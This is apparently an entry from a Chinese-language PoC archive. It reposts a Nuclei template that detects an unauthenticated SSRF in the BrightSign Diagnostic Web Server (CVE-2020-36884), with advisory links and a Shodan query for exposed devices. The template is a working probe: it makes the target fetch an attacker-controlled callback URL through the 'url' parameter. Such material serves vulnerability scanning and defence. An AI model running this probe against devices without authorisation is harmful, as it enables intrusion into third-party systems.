---
title: 'brightsign-dsdws-ssrf: BrightSign Digital Signage Diagnostic Web Server 8.2.26 Unauthenticated - SSRF'
cve: ''
severity: 中危
type: ''
vendor: ''
product: BrightSign Digital Signage Diagnostic Web Server 8.2.26
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/brightsign-dsdws-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/nI5Fn7zmDmQR83tgliQsPsTiLrgZZuAxicGF9UO7iNGP8i9rQfdFnVKH-WeAXuiVaaleoOWojhSkLzSHkpfojPcbTpA1EghB-0khCOCZW1JkVJSGC5reltfxQKNWnIHIB_W3WE0NONJkxhZbHMr6kgOAlg
references:
- https://www.exploit-db.com/exploits/48843
- https://www.vulncheck.com/advisories/brightsign-digital-signage-diagnostic-web-server-unauthenticated-ssrf
- https://nvd.nist.gov/vuln/detail/CVE-2020-36884
- https://github.com/advisories/GHSA-86rv-3v3v-xmw6
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2020-5595.php
- https://exchange.xforce.ibmcloud.com/vulnerabilities/189207
- https://cve.circl.lu/search?vendor=BrightSign,+LLC&product=BrightSign+Digital+Signage+Diagnostic+Web+Server
---

# brightsign-dsdws-ssrf: BrightSign Digital Signage Diagnostic Web Server 8.2.26 Unauthenticated - SSRF

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nI5Fn7zmDmQR83tgliQsPsTiLrgZZuAxicGF9UO7iNGP8i9rQfdFnVKH-WeAXuiVaaleoOWojhSkLzSHkpfojPcbTpA1EghB-0khCOCZW1JkVJSGC5reltfxQKNWnIHIB_W3WE0NONJkxhZbHMr6kgOAlg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：BrightSign Digital Signage Diagnostic Web Server 8.2.26
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Unauthenticated Server-Side Request Forgery (SSRF) vulnerability exists in the BrightSign digital signage media player affecting the Diagnostic Web Server (DWS). The application parses user supplied data in the 'url' GET parameter to construct a diagnostics request to the Download Speed Test service.

## PoC

```yaml
id: brightsign-dsdws-ssrf

info:
  name: BrightSign Digital Signage Diagnostic Web Server 8.2.26 Unauthenticated - SSRF
  author: 0x_Akoko
  severity: medium
  description: Unauthenticated Server-Side Request Forgery (SSRF) vulnerability exists in the BrightSign digital signage media player affecting the Diagnostic Web Server (DWS). The application parses user supplied data in the 'url' GET parameter to construct a diagnostics request to the Download Speed Test service.
  reference:
    - https://brightsign.zendesk.com/hc/en-us/articles/360056180694-Regarding-Advisory-ID-ZSL-2020-5595
    - https://www.zeroscience.mk/codes/brightsign_ssrf.txt
  classification:
    cwe-id: CWE-918
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"BrightSign"
  tags: ssrf,brightsign,unauth,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/speedtest?url={{interactsh-url}}'

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the HTTP Interaction
        words:
          - "http"

      - type: dsl
        dsl:
          - 'contains(body_1, "Downloaded")'
# digest: 4a0a0047304502210095923d5c269527e2ed2c0198a37280e2f7b83b770513a3498196ec6d04378d0b02204385b3715d191ee96bb12238fe4f7a296f2c40815e07724e41c98ed163b377bc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_brightsign-dsdws-ssrf-brightsign-digital-signage-diagnostic-web-server-8-2-26-unauthentica.yaml`](../../pocs/2025/2025_brightsign-dsdws-ssrf-brightsign-digital-signage-diagnostic-web-server-8-2-26-unauthentica.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/brightsign-dsdws-ssrf.yaml
- https://www.exploit-db.com/exploits/48843
- https://www.vulncheck.com/advisories/brightsign-digital-signage-diagnostic-web-server-unauthenticated-ssrf
- https://nvd.nist.gov/vuln/detail/CVE-2020-36884
- https://github.com/advisories/GHSA-86rv-3v3v-xmw6
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2020-5595.php
- https://exchange.xforce.ibmcloud.com/vulnerabilities/189207
- https://cve.circl.lu/search?vendor=BrightSign,+LLC&product=BrightSign+Digital+Signage+Diagnostic+Web+Server
